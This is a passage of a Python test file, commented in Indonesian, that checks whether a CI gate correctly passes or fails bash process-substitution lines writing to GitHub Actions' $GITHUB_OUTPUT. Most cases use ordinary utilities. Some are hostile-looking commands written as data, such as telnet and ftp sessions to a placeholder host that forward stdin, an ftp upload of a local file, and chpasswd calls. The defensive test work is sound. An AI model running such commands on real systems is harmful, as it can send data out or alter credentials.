                        '> >(iptables-nft-restore --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'iptables-nft-restore --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341654',
                        '> >(iptables-restore --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'iptables-restore --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341655',
                        '> >(lzmore --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'lzmore --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341656',
                        '> >(xzmore --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'xzmore --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341657',
                        '> >(zmore --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'zmore --bogus: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341658',
                        '> >(nl -Z -; cat >> "$GITHUB_OUTPUT")',
                        'nl -Z: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341659',
                        '> >(chpasswd -Z -; cat >> "$GITHUB_OUTPUT")',
                        'chpasswd -Z: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341660',
                        '> >(pr -Z -; cat >> "$GITHUB_OUTPUT")',
                        'pr -Z: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341661',
                        '> >(bunzip2 -Z -; cat >> "$GITHUB_OUTPUT")',
                        'bunzip2 -Z: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341662',
                        '> >(xz -Z -; cat >> "$GITHUB_OUTPUT")',
                        'xz -Z: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341663',
                        '> >(zstd -Z -; cat >> "$GITHUB_OUTPUT")',
                        'zstd -Z: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341664',
                        '> >(iptables-restore -Z -; cat >> "$GITHUB_OUTPUT")',
                        'iptables-restore -Z: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341665',
                        '> >(zmore -Z -; cat >> "$GITHUB_OUTPUT")',
                        'zmore -Z: opsi tak dikenal, biner menolak sebelum baca stdin: gerbang lolos (Audit 3404)', True)
    skenario_substitusi(tmp, 'sub341666',
                        '> >(less --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'less --bogus: biner tetap membaca stdin walau ada --bogus: gerbang gagal (Audit 3416)', False)
    skenario_substitusi(tmp, 'sub341667',
                        '> >(nslookup --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'nslookup --bogus: biner tetap membaca stdin walau ada --bogus: gerbang gagal (Audit 3416)', False)
    skenario_substitusi(tmp, 'sub341668',
                        '> >(pinentry --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'pinentry --bogus: biner tetap membaca stdin walau ada --bogus: gerbang gagal (Audit 3416)', False)
    skenario_substitusi(tmp, 'sub341669',
                        '> >(pinentry-curses --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'pinentry-curses --bogus: biner tetap membaca stdin walau ada --bogus: gerbang gagal (Audit 3416)', False)
    skenario_substitusi(tmp, 'sub341670',
                        '> >(pager --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'pager --bogus: biner tetap membaca stdin walau ada --bogus: gerbang gagal (Audit 3416)', False)
    skenario_substitusi(tmp, 'sub341671',
                        '> >(sensible-pager --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'sensible-pager --bogus: biner tetap membaca stdin walau ada --bogus: gerbang gagal (Audit 3416)', False)
    skenario_substitusi(tmp, 'sub341672',
                        '> >(lzless --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'lzless --bogus: biner tetap membaca stdin walau ada --bogus: gerbang gagal (Audit 3416)', False)
    skenario_substitusi(tmp, 'sub341673',
                        '> >(xzless --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'xzless --bogus: biner tetap membaca stdin walau ada --bogus: gerbang gagal (Audit 3416)', False)
    skenario_substitusi(tmp, 'sub341674',
                        '> >(zless --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'zless --bogus: biner tetap membaca stdin walau ada --bogus: gerbang gagal (Audit 3416)', False)
    skenario_substitusi(tmp, 'sub341675',
                        '> >(bzless --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'bzless --bogus: biner tetap membaca stdin walau ada --bogus: gerbang gagal (Audit 3416)', False)
    skenario_substitusi(tmp, 'sub341676',
                        '> >(bzmore --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'bzmore --bogus: biner tetap membaca stdin walau ada --bogus: gerbang gagal (Audit 3416)', False)
    skenario_substitusi(tmp, 'sub341677',
                        '> >(instmodsh --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'instmodsh --bogus: biner tetap membaca stdin walau ada --bogus: gerbang gagal (Audit 3416)', False)

    skenario_substitusi(tmp, 'sub341701',
                        '> >(xzmore -; cat >> "$GITHUB_OUTPUT")',
                        'xzmore -: "-" nama berkas harfiah, bukan stdin: gerbang lolos (Audit 3405)', True)

    skenario_substitusi(tmp, 'sub341702',
                        '> >(lzmore -; cat >> "$GITHUB_OUTPUT")',
                        'lzmore -: "-" nama berkas harfiah, bukan stdin: gerbang lolos (Audit 3405)', True)

    skenario_substitusi(tmp, 'sub341703',
                        '> >(xzmore --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'xzmore --bogus -: opsi tak dikenal + "-" berkas: gerbang lolos (Audit 3417)', True)

    skenario_substitusi(tmp, 'sub341704',
                        '> >(lzmore --bogus -; cat >> "$GITHUB_OUTPUT")',
                        'lzmore --bogus -: opsi tak dikenal + "-" berkas: gerbang lolos (Audit 3417)', True)

    skenario_substitusi(tmp, 'sub341705',
                        '> >(zmore -; cat >> "$GITHUB_OUTPUT")',
                        'zmore -: "-" tetap stdin (kontrol): gerbang gagal (Audit 3417)', False)

    skenario_substitusi(tmp, 'sub341706',
                        '> >(bzmore -; cat >> "$GITHUB_OUTPUT")',
                        'bzmore -: "-" tetap stdin (kontrol): gerbang gagal (Audit 3417)', False)

    skenario_substitusi(tmp, 'sub341707',
                        '> >(zless -; cat >> "$GITHUB_OUTPUT")',
                        'zless -: "-" tetap stdin (kontrol): gerbang gagal (Audit 3417)', False)

    skenario_substitusi(tmp, 'sub341708',
                        '> >(bzless -; cat >> "$GITHUB_OUTPUT")',
                        'bzless -: "-" tetap stdin (kontrol): gerbang gagal (Audit 3417)', False)

    skenario_substitusi(tmp, 'sub341709',
                        '> >(xzless -; cat >> "$GITHUB_OUTPUT")',
                        'xzless -: "-" tetap stdin (kontrol): gerbang gagal (Audit 3417)', False)

    skenario_substitusi(tmp, 'sub341710',
                        '> >(lzless -; cat >> "$GITHUB_OUTPUT")',
                        'lzless -: "-" tetap stdin (kontrol): gerbang gagal (Audit 3417)', False)

    skenario_substitusi(tmp, 'sub341801',
                        '> >(php -vr -; cat >> "$GITHUB_OUTPUT")',
                        'php -vr: bundel berisi -v versi keluar: gerbang lolos (Audit 3406)', True)
    skenario_substitusi(tmp, 'sub341802',
                        '> >(php -rv -; cat >> "$GITHUB_OUTPUT")',
                        'php -rv: -r menelan "v" sebagai kode lalu keluar: gerbang lolos (Audit 3406)', True)
    skenario_substitusi(tmp, 'sub341803',
                        '> >(php -hv -; cat >> "$GITHUB_OUTPUT")',
                        'php -hv: bundel berisi -h bantuan keluar: gerbang lolos (Audit 3406)', True)
    skenario_substitusi(tmp, 'sub341804',
                        '> >(php -vh -; cat >> "$GITHUB_OUTPUT")',
                        'php -vh: bundel berisi -v versi keluar: gerbang lolos (Audit 3406)', True)
    skenario_substitusi(tmp, 'sub341805',
                        '> >(php -vz -; cat >> "$GITHUB_OUTPUT")',
                        'php -vz: bundel berisi -v versi keluar: gerbang lolos (Audit 3406)', True)
    skenario_substitusi(tmp, 'sub341806',
                        '> >(php -zv -; cat >> "$GITHUB_OUTPUT")',
                        'php -zv: -z menelan "v" satu huruf (ekstensi gagal): gerbang lolos (Audit 3406)', True)
    skenario_substitusi(tmp, 'sub341807',
                        '> >(ruby -vh -; cat >> "$GITHUB_OUTPUT")',
                        'ruby -vh: -h bantuan keluar: gerbang lolos (Audit 3406)', True)
    skenario_substitusi(tmp, 'sub341808',
                        '> >(ruby -hv -; cat >> "$GITHUB_OUTPUT")',
                        'ruby -hv: -h bantuan keluar: gerbang lolos (Audit 3406)', True)
    skenario_substitusi(tmp, 'sub341809',
                        '> >(ruby -rv -; cat >> "$GITHUB_OUTPUT")',
                        'ruby -rv: -r menelan "v" satu huruf (require gagal): gerbang lolos (Audit 3406)', True)
    skenario_substitusi(tmp, 'sub341810',
                        '> >(ruby -vr -; cat >> "$GITHUB_OUTPUT")',
                        'ruby -vr: -r menelan "-" berikut (require gagal): gerbang lolos (Audit 3406)', True)
    skenario_substitusi(tmp, 'sub341811',
                        '> >(ruby -r -h; cat >> "$GITHUB_OUTPUT")',
                        'ruby -r -h: -r menelan "-h" (require gagal): gerbang lolos (Audit 3406)', True)
    skenario_substitusi(tmp, 'sub341812',
                        '> >(ruby -C -h; cat >> "$GITHUB_OUTPUT")',
                        'ruby -C -h: -C menelan "-h" (chdir gagal): gerbang lolos (Audit 3406)', True)
    skenario_substitusi(tmp, 'sub341813',
                        '> >(ruby -E -h; cat >> "$GITHUB_OUTPUT")',
                        'ruby -E -h: -E menelan "-h" (encoding tak dikenal): gerbang lolos (Audit 3406)', True)
    skenario_substitusi(tmp, 'sub341814',
                        '> >(ruby -K -h; cat >> "$GITHUB_OUTPUT")',
                        'ruby -K -h: -K menelan "-h" (kcode tak dikenal): gerbang lolos (Audit 3406)', True)
    skenario_substitusi(tmp, 'sub341815',
                        '> >(ruby --encoding -h; cat >> "$GITHUB_OUTPUT")',
                        'ruby --encoding -h: --encoding menelan "-h": gerbang lolos (Audit 3406)', True)
    skenario_substitusi(tmp, 'sub341816',
                        "> >(php -r'echo 1;'; cat >> \"$GITHUB_OUTPUT\")",
                        'php -r menempel: -r menelan nilai menempel sebagai kode: gerbang lolos (Audit 3418)', True)
    skenario_substitusi(tmp, 'sub341817',
                        "> >(ruby -e'puts 1'; cat >> \"$GITHUB_OUTPUT\")",
                        'ruby -e menempel: -e menelan nilai menempel sebagai kode: gerbang lolos (Audit 3418)', True)

    skenario_substitusi(tmp, 'sub343801',
                        '> >(patch --stri 1 -; cat >> "$GITHUB_OUTPUT")',
                        'patch --stri 1: singkatan --strip, biner membaca stdin: gerbang gagal (Audit 3427)', False)
    skenario_substitusi(tmp, 'sub343802',
                        '> >(patch --deb 5 -; cat >> "$GITHUB_OUTPUT")',
                        'patch --deb 5: singkatan --debug, biner membaca stdin: gerbang gagal (Audit 3427)', False)
    skenario_substitusi(tmp, 'sub343803',
                        '> >(patch --sile -; cat >> "$GITHUB_OUTPUT")',
                        'patch --sile: singkatan --silent, biner membaca stdin: gerbang gagal (Audit 3427)', False)
    skenario_substitusi(tmp, 'sub343804',
                        '> >(patch --dr -; cat >> "$GITHUB_OUTPUT")',
                        'patch --dr: singkatan --dry-run, biner membaca stdin: gerbang gagal (Audit 3427)', False)
    skenario_substitusi(tmp, 'sub343805',
                        '> >(iptables-restore --tabl filter; cat >> "$GITHUB_OUTPUT")',
                        'iptables-restore --tabl filter: singkatan --table, biner membaca stdin: gerbang gagal (Audit 3427)', False)
    skenario_substitusi(tmp, 'sub343806',
                        '> >(iptables-restore --tab filter; cat >> "$GITHUB_OUTPUT")',
                        'iptables-restore --tab filter: singkatan --table, biner membaca stdin: gerbang gagal (Audit 3427)', False)
    skenario_substitusi(tmp, 'sub343807',
                        '> >(iptables-restore --ta filter; cat >> "$GITHUB_OUTPUT")',
                        'iptables-restore --ta filter: singkatan --table, biner membaca stdin: gerbang gagal (Audit 3427)', False)
    skenario_substitusi(tmp, 'sub343808',
                        '> >(iptables-restore --tabl=filter; cat >> "$GITHUB_OUTPUT")',
                        'iptables-restore --tabl=filter: singkatan bentuk =, tanpa operand berkas - baca stdin: gerbang gagal (Audit 3438)', False)
    skenario_substitusi(tmp, 'sub343809',
                        '> >(iptables-restore --verb -; cat >> "$GITHUB_OUTPUT")',
                        'iptables-restore --verb -: singkatan --verbose (bendera, bukan bernilai) - "-" tetap operand stdin: gerbang gagal (Audit 3438)', False)
    skenario_substitusi(tmp, 'sub343810',
                        '> >(iptables-restore --nofl -; cat >> "$GITHUB_OUTPUT")',
                        'iptables-restore --nofl -: singkatan --noflush (bendera) - "-" tetap operand stdin: gerbang gagal (Audit 3438)', False)
    skenario_substitusi(tmp, 'sub343811',
                        '> >(iptables-restore --coun -; cat >> "$GITHUB_OUTPUT")',
                        'iptables-restore --coun -: singkatan --counters (bendera) - "-" tetap operand stdin: gerbang gagal (Audit 3438)', False)
    # Audit 3428: xz --files[=FILE] keluarga xz - bentuk =
    # Audit 3428: tanpa operand "-" lolos, dengan "-" menguras;
    # Audit 3428: bentuk terpisah selalu menguras (daftar dari
    # Audit 3428: stdin). Skenario ini menutup G2 + H-G2.
    skenario_substitusi(tmp, 'sub343901',
                        '> >(xz --files daftar.txt -; cat >> "$GITHUB_OUTPUT")',
                        'xz --files daftar.txt -: bentuk terpisah, daftar dari stdin: gerbang gagal (Audit 3428)', False)
    skenario_substitusi(tmp, 'sub343902',
                        '> >(xz --files=daftar.txt -; cat >> "$GITHUB_OUTPUT")',
                        'xz --files=daftar.txt -: nilai berkas, "-" tetap data stdin: gerbang gagal (Audit 3428)', False)
    skenario_substitusi(tmp, 'sub343903',
                        '> >(xz --files=- -; cat >> "$GITHUB_OUTPUT")',
                        'xz --files=- -: nilai "-" berarti daftar dari stdin: gerbang gagal (Audit 3428)', False)
    skenario_substitusi(tmp, 'sub343904',
                        '> >(xz --files0 daftar.txt -; cat >> "$GITHUB_OUTPUT")',
                        'xz --files0 daftar.txt -: bentuk terpisah, daftar dari stdin: gerbang gagal (Audit 3428)', False)
    skenario_substitusi(tmp, 'sub343905',
                        '> >(xz --files0=daftar.txt -; cat >> "$GITHUB_OUTPUT")',
                        'xz --files0=daftar.txt -: nilai berkas, "-" tetap data stdin: gerbang gagal (Audit 3428)', False)
    skenario_substitusi(tmp, 'sub343906',
                        '> >(unxz --files daftar.txt -; cat >> "$GITHUB_OUTPUT")',
                        'unxz --files daftar.txt -: bentuk terpisah, daftar dari stdin: gerbang gagal (Audit 3428)', False)
    skenario_substitusi(tmp, 'sub343907',
                        '> >(lzma --files daftar.txt -; cat >> "$GITHUB_OUTPUT")',
                        'lzma --files daftar.txt -: bentuk terpisah, daftar dari stdin: gerbang gagal (Audit 3428)', False)
    skenario_substitusi(tmp, 'sub343908',
                        '> >(xz --files - -; cat >> "$GITHUB_OUTPUT")',
                        'xz --files - -: nilai "-" terpisah, daftar dari stdin: gerbang gagal (Audit 3428)', False)
    # Audit 3429: bendera info huruf pendek (-h/-V/-v/-H) pada
    # Audit 3429: 12 perintah _PEMBACA_STDIN - biner mencetak
    # Audit 3429: bantuan/versi lalu keluar tanpa membaca stdin.
    # Audit 3429: 22 instans pengunci (H-G3).
    skenario_substitusi(tmp, 'sub344001',
                        '> >(gzip -h -; cat >> "$GITHUB_OUTPUT")',
                        'gzip -h -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344002',
                        '> >(xz -h -; cat >> "$GITHUB_OUTPUT")',
                        'xz -h -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344003',
                        '> >(zstd -h -; cat >> "$GITHUB_OUTPUT")',
                        'zstd -h -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344004',
                        '> >(c++filt -h -; cat >> "$GITHUB_OUTPUT")',
                        'c++filt -h -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344005',
                        '> >(shasum -h -; cat >> "$GITHUB_OUTPUT")',
                        'shasum -h -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344006',
                        '> >(pod2text -h -; cat >> "$GITHUB_OUTPUT")',
                        'pod2text -h -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344007',
                        '> >(bzip2 -h -; cat >> "$GITHUB_OUTPUT")',
                        'bzip2 -h -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344008',
                        '> >(bunzip2 -h -; cat >> "$GITHUB_OUTPUT")',
                        'bunzip2 -h -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344009',
                        '> >(unxz -h -; cat >> "$GITHUB_OUTPUT")',
                        'unxz -h -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344010',
                        '> >(lzma -h -; cat >> "$GITHUB_OUTPUT")',
                        'lzma -h -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344011',
                        '> >(chpasswd -h -; cat >> "$GITHUB_OUTPUT")',
                        'chpasswd -h -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344012',
                        '> >(newusers -h -; cat >> "$GITHUB_OUTPUT")',
                        'newusers -h -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344013',
                        '> >(gzip -V -; cat >> "$GITHUB_OUTPUT")',
                        'gzip -V -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344014',
                        '> >(xz -V -; cat >> "$GITHUB_OUTPUT")',
                        'xz -V -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344015',
                        '> >(zstd -V -; cat >> "$GITHUB_OUTPUT")',
                        'zstd -V -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344016',
                        '> >(bzip2 -V -; cat >> "$GITHUB_OUTPUT")',
                        'bzip2 -V -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344017',
                        '> >(bunzip2 -V -; cat >> "$GITHUB_OUTPUT")',
                        'bunzip2 -V -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344018',
                        '> >(unxz -V -; cat >> "$GITHUB_OUTPUT")',
                        'unxz -V -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344019',
                        '> >(lzma -V -; cat >> "$GITHUB_OUTPUT")',
                        'lzma -V -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344020',
                        '> >(shasum -v -; cat >> "$GITHUB_OUTPUT")',
                        'shasum -v -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344021',
                        '> >(zstd -H -; cat >> "$GITHUB_OUTPUT")',
                        'zstd -H -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    skenario_substitusi(tmp, 'sub344022',
                        '> >(xz -H -; cat >> "$GITHUB_OUTPUT")',
                        'xz -H -: bendera info, biner keluar tanpa baca stdin: gerbang lolos (Audit 3429)', True)
    # Audit 3454: penjaga _INFO_HURUF sadar-nilai -
    # huruf info yang menjadi NILAI opsi bernilai
    # bukan bantuan (biner menguras stdin) - 7 bentuk
    # pemicu Audit 3454 (gerbang gagal) + 6 kontrol
    # BENAR yang wajib tetap lolos (nilai "-h" tak
    # sah / bukan nilai / parser menolak - semua
    # terprobe biner). Konvensi berkas: False =
    # gerbang gagal/menguras.
    skenario_substitusi(tmp, 'sub345401',
                        '> >(gzip -S -h -; cat >> "$GITHUB_OUTPUT")',
                        'gzip -S -h -: "-h" nilai --suffix, biner mengompresi stdin: gerbang gagal (Audit 3454)', False)
    skenario_substitusi(tmp, 'sub345402',
                        '> >(gzip -S -V -; cat >> "$GITHUB_OUTPUT")',
                        'gzip -S -V -: "-V" nilai --suffix, biner mengompresi stdin: gerbang gagal (Audit 3454)', False)
    skenario_substitusi(tmp, 'sub345403',
                        '> >(xz -S -h -; cat >> "$GITHUB_OUTPUT")',
                        'xz -S -h -: "-h" nilai --suffix, biner mengompresi stdin: gerbang gagal (Audit 3454)', False)
    skenario_substitusi(tmp, 'sub345404',
                        '> >(lzma -S -h -; cat >> "$GITHUB_OUTPUT")',
                        'lzma -S -h -: "-h" nilai --suffix, biner mengompresi stdin: gerbang gagal (Audit 3454)', False)
    skenario_substitusi(tmp, 'sub345405',
                        '> >(unxz -S -h -; cat >> "$GITHUB_OUTPUT")',
                        'unxz -S -h -: "-h" nilai --suffix, biner membaca stdin: gerbang gagal (Audit 3454)', False)
    skenario_substitusi(tmp, 'sub345406',
                        '> >(cut --output-delimiter -h -f1 -; cat >> "$GITHUB_OUTPUT")',
                        'cut --output-delimiter -h -f1 -: "-h" nilai delimiter, biner mencetak stdin: gerbang gagal (Audit 3454)', False)
    skenario_substitusi(tmp, 'sub345407',
                        '> >(pod2text -q -h -; cat >> "$GITHUB_OUTPUT")',
                        'pod2text -q -h -: "-h" nilai --quotes, biner membaca stdin: gerbang gagal (Audit 3454)', False)
    skenario_substitusi(tmp, 'sub345408',
                        '> >(c++filt -s -h -; cat >> "$GITHUB_OUTPUT")',
                        'c++filt -s -h -: "-h" bukan gaya demangling, biner mati sebelum baca stdin: gerbang lolos (Audit 3454)', True)
    skenario_substitusi(tmp, 'sub345409',
                        '> >(pod2text -o -h -; cat >> "$GITHUB_OUTPUT")',
                        'pod2text -o -h -: -o bendera overstrike, "-h" bantuan: gerbang lolos (Audit 3454)', True)
    skenario_substitusi(tmp, 'sub345410',
                        '> >(chpasswd -R -h -; cat >> "$GITHUB_OUTPUT")',
                        'chpasswd -R -h -: "-h" bukan jalur absolut, biner mati sebelum baca stdin: gerbang lolos (Audit 3454)', True)
    skenario_substitusi(tmp, 'sub345411',
                        '> >(zstd -o -h -; cat >> "$GITHUB_OUTPUT")',
                        'zstd -o -h -: parser zstd tak menelan nilai mirip-opsi, biner mati: gerbang lolos (Audit 3454)', True)
    skenario_substitusi(tmp, 'sub345412',
                        '> >(xz --block-size -h -; cat >> "$GITHUB_OUTPUT")',
                        'xz --block-size -h -: "-h" bukan ukuran, biner mati sebelum baca stdin: gerbang lolos (Audit 3454)', True)
    skenario_substitusi(tmp, 'sub345413',
                        '> >(pod2text -i -h -; cat >> "$GITHUB_OUTPUT")',
                        'pod2text -i -h -: "-h" bukan angka, biner mati sebelum baca stdin: gerbang lolos (Audit 3454)', True)
    # Audit 3455: rantai singkatan unik opsi bernilai +
    # penjaga _INFO_HURUF - perbaikan satu sisi saja tak
    # menutup celah (Audit 3454 saja: bentuk singkatan
    # tetap lolos). 4 bentuk pemicu (gerbang gagal) +
    # 2 kontrol patch yang sudah benar (blok patch
    # Audit 3427) + 1 bentuk penuh sebagai jangkar.
    skenario_substitusi(tmp, 'sub345501',
                        '> >(gzip --suffi -h -; cat >> "$GITHUB_OUTPUT")',
                        'gzip --suffi -h -: singkatan --suffix, "-h" nilainya, biner menguras: gerbang gagal (Audit 3455)', False)
    skenario_substitusi(tmp, 'sub345502',
                        '> >(gzip --suf -h -; cat >> "$GITHUB_OUTPUT")',
                        'gzip --suf -h -: singkatan --suffix, "-h" nilainya, biner menguras: gerbang gagal (Audit 3455)', False)
    skenario_substitusi(tmp, 'sub345503',
                        '> >(cut --output-delimite -h -f1 -; cat >> "$GITHUB_OUTPUT")',
                        'cut --output-delimite -h -f1 -: singkatan --output-delimiter, "-h" nilainya: gerbang gagal (Audit 3455)', False)
    skenario_substitusi(tmp, 'sub345504',
                        '> >(cut --out -h -f1 -; cat >> "$GITHUB_OUTPUT")',
                        'cut --out -h -f1 -: singkatan --output-delimiter, "-h" nilainya: gerbang gagal (Audit 3455)', False)
    skenario_substitusi(tmp, 'sub345505',
                        '> >(patch --suffix -h -; cat >> "$GITHUB_OUTPUT")',
                        'patch --suffix -h -: blok patch sudah menyelesaikan singkatan + normalisasi: gerbang gagal (Audit 3455)', False)
    skenario_substitusi(tmp, 'sub345506',
                        '> >(patch --suff -h -; cat >> "$GITHUB_OUTPUT")',
                        'patch --suff -h -: blok patch sudah menyelesaikan singkatan + normalisasi: gerbang gagal (Audit 3455)', False)
    skenario_substitusi(tmp, 'sub345507',
                        '> >(gzip --suffix -h -; cat >> "$GITHUB_OUTPUT")',
                        'gzip --suffix -h -: bentuk penuh, "-h" nilai --suffix, biner menguras: gerbang gagal (Audit 3455)', False)
    # Audit 3456: FP 'utmpdump -' - "-" adalah nama
    # berkas harfiah (biner: "cannot open -", rc=1),
    # bukan stdin; tanpa operand / dengan /dev/stdin
    # utmpdump BENAR membaca stdin (kontrol sudah ada:
    # sub596 telanjang, sub991 -o hasil, sub632 -h).
    skenario_substitusi(tmp, 'sub345601',
                        '> >(utmpdump -; cat >> "$GITHUB_OUTPUT")',
                        'utmpdump -: "-" nama berkas harfiah, biner tak membaca stdin: gerbang lolos (Audit 3456)', True)
    skenario_substitusi(tmp, 'sub345602',
                        '> >(utmpdump -o -h -; cat >> "$GITHUB_OUTPUT")',
                        'utmpdump -o -h -: "-h" nilai -o, "-" tetap nama berkas: gerbang lolos (Audit 3456)', True)
    skenario_substitusi(tmp, 'sub345603',
                        '> >(utmpdump /dev/stdin; cat >> "$GITHUB_OUTPUT")',
                        'utmpdump /dev/stdin: fd-0 DIBACA biner ("Utmp dump of /dev/stdin"): gerbang gagal (Audit 3456)', False)
    skenario_substitusi(tmp, 'sub345604',
                        '> >(utmpdump -o hasil -; cat >> "$GITHUB_OUTPUT")',
                        'utmpdump -o hasil -: "-" operand nama berkas, biner gagal buka: gerbang lolos (Audit 3456)', True)

    # Audit 3460/3476: ftp/telnet/fzf/delta kini dimodelkan -
    # vonis dari dokumentasi otoritatif (man FreeBSD/OpenBSD,
    # README fzf, source main.rs delta), bukan tebakan.
    skenario_substitusi(tmp, 'sub346001',
                        '> >(ftp; cat >> "$GITHUB_OUTPUT")',
                        'ftp telanjang: interpreter baca perintah dari stdin: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346002',
                        '> >(ftp -; cat >> "$GITHUB_OUTPUT")',
                        'ftp -: host "-" gagal setpeer lalu jatuh ke interpreter: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346003',
                        '> >(ftp host; cat >> "$GITHUB_OUTPUT")',
                        'ftp host: sambung lalu interpreter baca stdin: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346004',
                        '> >(ftp 127.0.0.1; cat >> "$GITHUB_OUTPUT")',
                        'ftp 127.0.0.1: host lalu interpreter: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346005',
                        '> >(ftp host 21; cat >> "$GITHUB_OUTPUT")',
                        'ftp host 21: host+port lalu interpreter: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346006',
                        '> >(ftp -n host; cat >> "$GITHUB_OUTPUT")',
                        'ftp -n host: bendera lalu interpreter: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346007',
                        '> >(ftp ftp://host/file; cat >> "$GITHUB_OUTPUT")',
                        'ftp ftp://host/file: auto-fetch, tak baca stdin: gerbang lolos (Audit 3460)', True)
    skenario_substitusi(tmp, 'sub346008',
                        '> >(ftp host:/file; cat >> "$GITHUB_OUTPUT")',
                        'ftp host:/file: bentuk host:path auto-fetch: gerbang lolos (Audit 3460)', True)
    skenario_substitusi(tmp, 'sub346009',
                        '> >(ftp -u ftp://host/file local.txt; cat >> "$GITHUB_OUTPUT")',
                        'ftp -u URL: unggah lalu keluar, tanpa interpreter: gerbang lolos (Audit 3460)', True)
    skenario_substitusi(tmp, 'sub346010',
                        '> >(ftp --help; cat >> "$GITHUB_OUTPUT")',
                        'ftp --help: bantuan, tak baca stdin: gerbang lolos (Audit 3460)', True)
    skenario_substitusi(tmp, 'sub346011',
                        '> >(telnet; cat >> "$GITHUB_OUTPUT")',
                        'telnet telanjang: command mode baca stdin: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346012',
                        '> >(telnet 127.0.0.1; cat >> "$GITHUB_OUTPUT")',
                        'telnet 127.0.0.1: sambung lalu stdin dikirim ke host: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346013',
                        '> >(telnet host 23; cat >> "$GITHUB_OUTPUT")',
                        'telnet host 23: host+port lalu stdin: gerbang gagal (Audit 3460)', False)
    skenario_substitusi(tmp, 'sub346014',
                        '> >(telnet -; cat >> "$GITHUB_OUTPUT")',
